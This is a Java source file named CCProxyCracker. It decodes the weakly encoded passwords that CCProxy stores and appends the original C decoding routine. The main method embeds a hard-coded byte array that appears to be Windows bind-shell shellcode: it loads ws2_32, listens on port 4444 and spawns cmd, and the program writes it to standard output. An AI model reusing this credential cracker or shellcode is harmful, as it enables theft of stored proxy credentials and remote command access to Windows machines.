/**
 *
 *      Copyright 2009 Aliet <exposito@hpss.ssp.sld.cu>
 *
 *      This program is free software; you can redistribute it and/or modify
 *      it under the terms of the GNU General Public License as published by
 *      the Free Software Foundation; either version 2 of the License, or
 *      (at your option) any later version.
 *
 *      This program is distributed in the hope that it will be useful,
 *      but WITHOUT ANY WARRANTY; without even the implied warranty of
 *      MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 *      GNU General Public License for more details.
 *
 *      You should have received a copy of the GNU General Public License
 *      along with this program; if not, write to the Free Software
 *      Foundation, Inc., 51 Franklin Street, Fifth Floor, Boston,
 *      MA 02110-1301, USA.
 */

package ccproxycracker;

import java.io.FileInputStream;
import java.io.FileNotFoundException;
import java.io.FileOutputStream;
import java.io.IOException;
import java.util.logging.Level;
import java.util.logging.Logger;
/**
 *
 * @author under
 */
public class CCProxyCracker {

    /**
     * @param args the command line arguments
     */
    public static void main(String[] args) {
//        if (args.length == 1 ) {
//            System.out.println("Clave Crackeada: "+passwordDecode(args[0]));
//            System.exit(0);
//        } else {
//            System.out.println("Uso: java -jar ccproxy-cracker.jar claveparadecodificar" +
//                               "\n\tejemplo: java -jar ccproxy-cracker.jar 883898884883");
//            System.exit(255);
//        }


//printHexFile("/home/under/sss.bin");
 final int[] hexput = { 0xfc,0x6a,0xeb,0x4d,0xe8,0xf9,0xff,0xff,0xff,0x60,0x8b,
                        0x6c,0x24,0x24,0x8b,0x45,0x3c,0x8b,0x7c,0x05,0x78,0x01,
                        0xef,0x8b,0x4f,0x18,0x8b,0x5f,0x20,0x01,0xeb,0x49,0x8b,
                        0x34,0x8b,0x01,0xee,0x31,0xc0,0x99,0xac,0x84,0xc0,0x74,
                        0x07,0xc1,0xca,0x0d,0x01,0xc2,0xeb,0xf4,0x3b,0x54,0x24,
                        0x28,0x75,0xe5,0x8b,0x5f,0x24,0x01,0xeb,0x66,0x8b,0x0c,
                        0x4b,0x8b,0x5f,0x1c,0x01,0xeb,0x03,0x2c,0x8b,0x89,0x6c,
                        0x24,0x1c,0x61,0xc3,0x31,0xdb,0x64,0x8b,0x43,0x30,0x8b,
                        0x40,0x0c,0x8b,0x70,0x1c,0xad,0x8b,0x40,0x08,0x5e,0x68,
                        0x8e,0x4e,0x0e,0xec,0x50,0xff,0xd6,0x66,0x53,0x66,0x68,
                        0x33,0x32,0x68,0x77,0x73,0x32,0x5f,0x54,0xff,0xd0,0x68,
                        0xcb,0xed,0xfc,0x3b,0x50,0xff,0xd6,0x5f,0x89,0xe5,0x66,
                        0x81,0xed,0x08,0x02,0x55,0x6a,0x02,0xff,0xd0,0x68,0xd9,
                        0x09,0xf5,0xad,0x57,0xff,0xd6,0x53,0x53,0x53,0x53,0x53,
                        0x43,0x53,0x43,0x53,0xff,0xd0,0x66,0x68,0x11,0x5c,0x66,
                        0x53,0x89,0xe1,0x95,0x68,0xa4,0x1a,0x70,0xc7,0x57,0xff,
                        0xd6,0x6a,0x10,0x51,0x55,0xff,0xd0,0x68,0xa4,0xad,0x2e,
                        0xe9,0x57,0xff,0xd6,0x53,0x55,0xff,0xd0,0x68,0xe5,0x49,
                        0x86,0x49,0x57,0xff,0xd6,0x50,0x54,0x54,0x55,0xff,0xd0,
                        0x93,0x68,0xe7,0x79,0xc6,0x79,0x57,0xff,0xd6,0x55,0xff,
                        0xd0,0x66,0x6a,0x64,0x66,0x68,0x63,0x6d,0x89,0xe5,0x6a,
                        0x50,0x59,0x29,0xcc,0x89,0xe7,0x6a,0x44,0x89,0xe2,0x31,
                        0xc0,0xf3,0xaa,0xfe,0x42,0x2d,0xfe,0x42,0x2c,0x93,0x8d,
                        0x7a,0x38,0xab,0xab,0xab,0x68,0x72,0xfe,0xb3,0x16,0xff,
                        0x75,0x44,0xff,0xd6,0x5b,0x57,0x52,0x51,0x51,0x51,0x6a,
                        0x01,0x51,0x51,0x55,0x51,0xff,0xd0,0x68,0xad,0xd9,0x05,
                        0xce,0x53,0xff,0xd6,0x6a,0xff,0xff,0x37,0xff,0xd0,0x8b,
                        0x57,0xfc,0x83,0xc4,0x64,0xff,0xd6,0x52,0xff,0xd0,0x68,
                        0xef,0xce,0xe0,0x60,0x53,0xff,0xd6,0xff,0xd0 };


     final byte[] hexbyteput = new byte[hexput.length];
        int j = 0;

          for (int i : hexput)
        {
            hexbyteput[j++] = (byte)i;
          }

//      int i = 0;
//       while (i < hexput.length) {
       System.out.write(hexbyteput,0,hexbyteput.length);
        System.out.println("");
         for (int c : hexput)
           System.out.print(c);



//
//       int read;
//       String cadena = "";
//        try {
//          while (!cadena.equals("quit")) {
//              cadena = "";
//            while ((read = System.in.read()) != 10 ) {
////                System.out.write((byte)read);
//                char caract = (char)read;
//
//                cadena += caract;
//            }
//                System.out.println(cadena);
//          }
//       for (int c : hexput)
//           System.out.write(c);
//       i++;
//      }
//        for (int i = 0x00; i <= 0xFF; i++) {
//            System.out.write(i);
//           System.out.print((char)i);
//
//        }
//        } catch (IOException ex) {
//            System.out.println("me cago en la puta");
//        }

//       for (int c : hexput)
//           System.out.write(c);
//       i++;
//      }

      
//        for (int i = 0x00; i <= 0xFF; i++) {
//            System.out.write(i);
//           System.out.print((char)i);
//
//        }
       
    }

private static void printHexFile(String filename){

FileInputStream in = null;
FileOutputStream out = null;
//char caracter = 0;
        try {
            in = new FileInputStream(filename);

        } catch (FileNotFoundException ex) {
            Logger.getLogger(CCProxyCracker.class.getName()).log(Level.SEVERE, null, ex);
        }
int i = 1,read;
        try {
            int outputascii[] = new int[in.available()];
            while ((read = in.read()) != -1) {
//                System.out.write(read);
                outputascii[i-1] = read;
                System.out.print((Integer.toHexString(read).length() == 2
                        ? Integer.toHexString(read).toUpperCase()
                        : "0"+Integer.toHexString(read).toUpperCase()) + " ");
                if (i%16 == 0)  {
                    System.out.print("\t");
                    for (int cont = i-16; cont <= i-16+15; cont++) {
                    System.out.write(outputascii[cont]);
//                       caracter = (char)outputascii[cont];
//                    System.out.print(caracter);
                    }
                    System.out.println("");
                }
                i++;
            }
        } catch (IOException ex) {
            Logger.getLogger(CCProxyCracker.class.getName()).log(Level.SEVERE, null, ex);
        }
}


    static String passwordDecode(String pass2Decode) {
        String decodedPass = "";
        for (int i = 0; i < pass2Decode.length()/3; i++) {
            String singleNumChar = "";
            singleNumChar = pass2Decode.substring(i * 3, (i * 3) + 3);
            int numCode = 0;
            try {
                numCode = Integer.parseInt(singleNumChar);
            } catch (NumberFormatException e) {
                System.out.println("La clave debe ser completamente de caracteres" +
                                   " numericos [0-9]\npor ej: 883898884883");
                System.exit(1);
            }
            numCode = 999 - numCode;
            char singleCarac = (char)numCode;
            decodedPass += singleCarac;
        }
        return decodedPass;
    }
}

/*
static void PasswordDecode(char * szPassword)
{
char szEncode[1024];
char strDecodePass[_MAX_BUF_LEN + 1]={""}, strPass[_MAX_BUF_LEN + 1]={""};
strcpy(strDecodePass, szPassword);
for(unsigned int i = 0; i < strlen(strDecodePass)/3; i ++)
{
char szCode[_MAX_BUF_LEN + 1];
strcpy(szCode, strDecodePass + i * 3);
szCode[3] = 0;
int nCode = atoi(szCode);
nCode = 999 - nCode;
sprintf(szEncode, "%c", nCode);
strcat(strPass, szEncode);
}

strcpy(szPassword, strPass);

return;
}; */